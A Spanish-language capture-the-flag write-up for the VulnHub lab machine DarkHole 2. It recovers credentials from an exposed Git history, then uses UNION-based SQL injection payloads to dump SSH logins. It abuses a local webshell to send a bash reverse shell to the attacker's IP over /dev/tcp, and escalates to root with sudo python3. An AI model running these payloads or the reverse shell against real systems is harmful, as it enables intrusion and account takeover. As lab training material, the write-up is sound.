---
title: DarkHole 2
os: Linux
difficulty: Fácil
date: 2026-12-03
tags:
  - VulnHub
  - SQLi
  - Git exposure
  - Info Disclosure
  - Reverse Shell
  - sudo
  - Privesc
  - Linux
draft: false
---

Write-up de la máquina **DarkHole 2** (VulnHub, Linux).

**Resumen de la cadena:** repositorio `.git` expuesto → `git-dumper` + `git log -p` para recuperar credenciales del historial → acceso al panel → **SQLi UNION-based** para volcar credenciales SSH → webshell local como `losy` (movimiento lateral) → **sudo `python3`** a root.

# Reconocimiento

Primero tenemos que descubrir cuál es la IP de la máquina vulnerable:

```bash
sudo netdiscover -r 192.168.1.1/24
```

![[Pasted image 20261203143412.png]]

La IP es: ``192.168.1.86``

## Escaneo de nmap

Escaneamos los puertos TCP abiertos:

```bash
sudo nmap -p- --min-rate 5000 -n -Pn 192.168.1.86 -oN puertos.txt
```

![[Pasted image 20261203145758.png]]

Extraemos los puertos separados por comas:

```bash
ports=$(grep -oP '^\d+(?=/tcp\s+open)' puertos.txt | paste -sd, -)
```

![[Pasted image 20261203145828.png]]

Versiones y scripts por defecto:

```bash
nmap -p $ports -sCV -n -Pn IP -oN servicios.txt
```

![[Pasted image 20261203150027.png]]

Como podemos observar, tenemos el puerto 22 (SSH) abierto y el puerto 80 (HTTP), en el que nmap nos ha encontrado un repositorio git.
En la página web también nos encontramos un login:

![[Pasted image 20261203150339.png]]

# Explotación

En el login de la aplicación web probamos varios payloads de SQL injection pero no funcionan, al igual que tampoco funcionan credenciales típicas como `admin` / `admin`.

## Fuga del repositorio Git expuesto

Con el `.git` que nmap encontró antes podemos reconstruir el repositorio entero —código fuente, histórico y credenciales que se "borraron"— usando la herramienta `git-dumper`.

### Instalación de git-dumper

```bash
git clone https://github.com/arthaud/git-dumper.git
cd git-dumper
pip install -r requirements.txt --break-system-packages
```

`git_dumper.py http://IP/.git/ repo` descarga el `.git` expuesto en el servidor y reconstruye con él todo el repositorio (código e historial de commits) en la carpeta `repo`:

```bash
python3 git_dumper.py http://192.168.1.86/.git/ repo
```

![[Pasted image 20261203173337.png]]

Entramos al directorio `repo`, donde se ha guardado todo:

```bash
cd repo
```

`git log -p` muestra cada commit junto con su *diff* completo, así que podemos leer el contenido de los cambios antiguos: en concreto, unas credenciales que se añadieron y luego se "borraron" en un commit posterior, pero que siguen vivas en el historial.

```bash
git log -p
```

Y encontramos unas credenciales hardcodeadas:

![[Pasted image 20261203173956.png]]

==Credenciales: lush@admin.com --> 321==

Probamos estas credenciales en el login y funcionan:

![[Pasted image 20261203174246.png]]

## SQL injection

Para analizarlo todo más cómodamente abro BurpSuite. En la URL vemos que se carga un parámetro `id=1`:

![[Pasted image 20261203174506.png]]

Probamos a meter una comilla para ver si salta algún error: interceptamos la petición con Burp, la mandamos al Repeater y le añadimos una comilla simple:

![[Pasted image 20261203174620.png]]

Nos da `500 Internal Server Error`. Para confirmar que es SQL injection probamos a añadir más comillas: con un número **par** de comillas no hay error (quedan balanceadas → consulta válida, 200), pero con un número **impar** vuelve el error (se rompe el emparejamiento de comillas → error de sintaxis, 500). Que el comportamiento dependa de las comillas confirma que nuestra entrada se está inyectando sin sanear en la consulta.

Con dos comillas:
![[Pasted image 20261203174834.png]]

Con tres comillas:
![[Pasted image 20261203174915.png]]

### Ordenar columnas

Primero tenemos que saber cuántas columnas hay usando `ORDER BY`, probando números hasta que salte el error:

```
1' ORDER BY 2-- -          200 OK
1' ORDER BY 3-- -          200 OK
1' ORDER BY 4-- -          200 OK
1' ORDER BY 5-- -          200 OK
1' ORDER BY 6-- -          200 OK
1' ORDER BY 7-- -          500 Internal Server Error
```

Así sabemos que hay **6 columnas**. Es importante mandar la query URL-encodeada, si no, dará error:

![[Pasted image 20261203180407.png]]

Una vez conocemos las columnas podemos confirmarlo de varias maneras. Como `id=1` apunta a mi propio perfil (con los datos rellenos), al intentar extraer información de la base de datos no se vería; por eso cambiamos a `id=2`:

Probamos con la siguiente query:
`2' UNION SELECT 1,2,3,4,5,6-- -` que pasada a URL-encoded es `2'+UNION+SELECT+1,2,3,4,5,6--+-`, y como vemos nos representa los números por pantalla:

![[Pasted image 20261203183649.png]]

![[Pasted image 20261203181502.png]]

Si por ejemplo cambiamos cualquier número de la query por `"test"`, también se representa:
`id=2'+UNION+SELECT+1,2,3,4,"test",6--+- `

![[Pasted image 20261203183717.png]]

![[Pasted image 20261203181555.png]]

### Extracción de nombre y versión de la db

Tomando de referencia las queries anteriores, podemos averiguar el nombre de la base de datos:

`id=2'+UNION+SELECT+1,2,3,4,database(),6--+-`

![[Pasted image 20261203183754.png]]

![[Pasted image 20261203181744.png]]

También podemos sacar la versión con `version()`:

`id=2'+UNION+SELECT+1,2,3,4,version(),6--+-`

![[Pasted image 20261203183835.png]]

![[Pasted image 20261203181852.png]]

### Extracción de tablas

Para extraer las tablas lanzamos:
`2'+UNION+SELECT+1,GROUP_CONCAT(table_name),3,4,5,6+FROM+information_schema.tables+WHERE+table_schema%3ddatabase()--+-`

![[Pasted image 20261203183926.png]]

![[Pasted image 20261203182224.png]]

Vemos que tenemos las tablas `users` y `ssh`.

### Listar columnas de ssh

`2'+UNION+SELECT+1,GROUP_CONCAT(column_name),3,4,5,6+FROM+information_schema.columns+WHERE+table_name%3d'ssh'--+-`

![[Pasted image 20261203184045.png]]

![[Pasted image 20261203182535.png]]

### Extracción de las credenciales

`2'+UNION+SELECT+1,user,pass,4,id,6+FROM+ssh--+-`

![[Pasted image 20261203184115.png]]

![[Pasted image 20261203183614.png]]

==Credenciales SSH: jehad --> fool==

## Acceso por SSH

```bash
ssh jehad@192.168.1.86
```

![[Pasted image 20261203184543.png]]

# Post-explotación

## Movimiento lateral: webshell interna → losy

Haciendo un `ls -la` en el directorio personal del usuario `jehad` encontramos los siguientes archivos:

![[Pasted image 20261203184758.png]]

Me llama la atención el `.bash_history`; mirando su contenido encontramos lo siguiente:

```bash
cat .bash_history
```

![[Pasted image 20261203184908.png]]

Parece que hay una webshell activa, así que pruebo a ejecutar un comando:

```bash
curl "http://127.0.0.1:9999/?cmd=id"
```

![[Pasted image 20261203185058.png]]

El `id` nos revela algo clave: esa webshell interna **corre como el usuario `losy`**, no como `jehad`. Es decir, aunque entramos por SSH como `jehad`, ejecutar comandos a través de ella nos da contexto de `losy` → acabamos de hacer un **movimiento lateral de `jehad` a `losy`**. Vamos a aprovecharlo para mandarnos una reverse shell y trabajar cómodos como `losy`.

En este caso usaremos esta: `bash -i >& /dev/tcp/IP/4444 0>&1`, pero la URL-encodeamos para que no dé problemas:

`bash+-c+'bash+-i+>%26+/dev/tcp/192.168.1.83/4444+0>%261'`

Nos ponemos a la escucha en el puerto configurado en el payload:

```bash
nc -nlvp 4444
```

![[Pasted image 20261203185541.png]]

```bash
curl "http://127.0.0.1:9999/?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.1.83/4444+0>%261'"
```

Y ya conseguimos acceso:

![[Pasted image 20261203190442.png]]

## Tratamiento de la TTY

```bash
script -qc /bin/bash /dev/null
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
export SHELL=bash
```

## Escalada de privilegios

Ahora que somos el usuario `losy` nos dirigimos a su directorio personal y listamos todos los archivos (los ocultos también):

```bash
cd /home/losy
ls -la
```

Encontramos lo siguiente:

![[Pasted image 20261203201741.png]]

Miramos el `.bash_history` y encontramos otras credenciales en texto plano:

```bash
cat .bash_history
```

![[Pasted image 20261203201857.png]]

==password: gang==

Con esa contraseña listamos qué podemos ejecutar como root en el sistema (introduciendo la contraseña encontrada):

![[Pasted image 20261203202116.png]]

Al poder ejecutar `python3` como root, nos lanzamos una bash con `sudo`:

```bash
sudo /usr/bin/python3
```

![[Pasted image 20261203202253.png]]

```python
import os
os.system('bash')
```

![[Pasted image 20261203202436.png]]

![[Pasted image 20261203202536.png]]
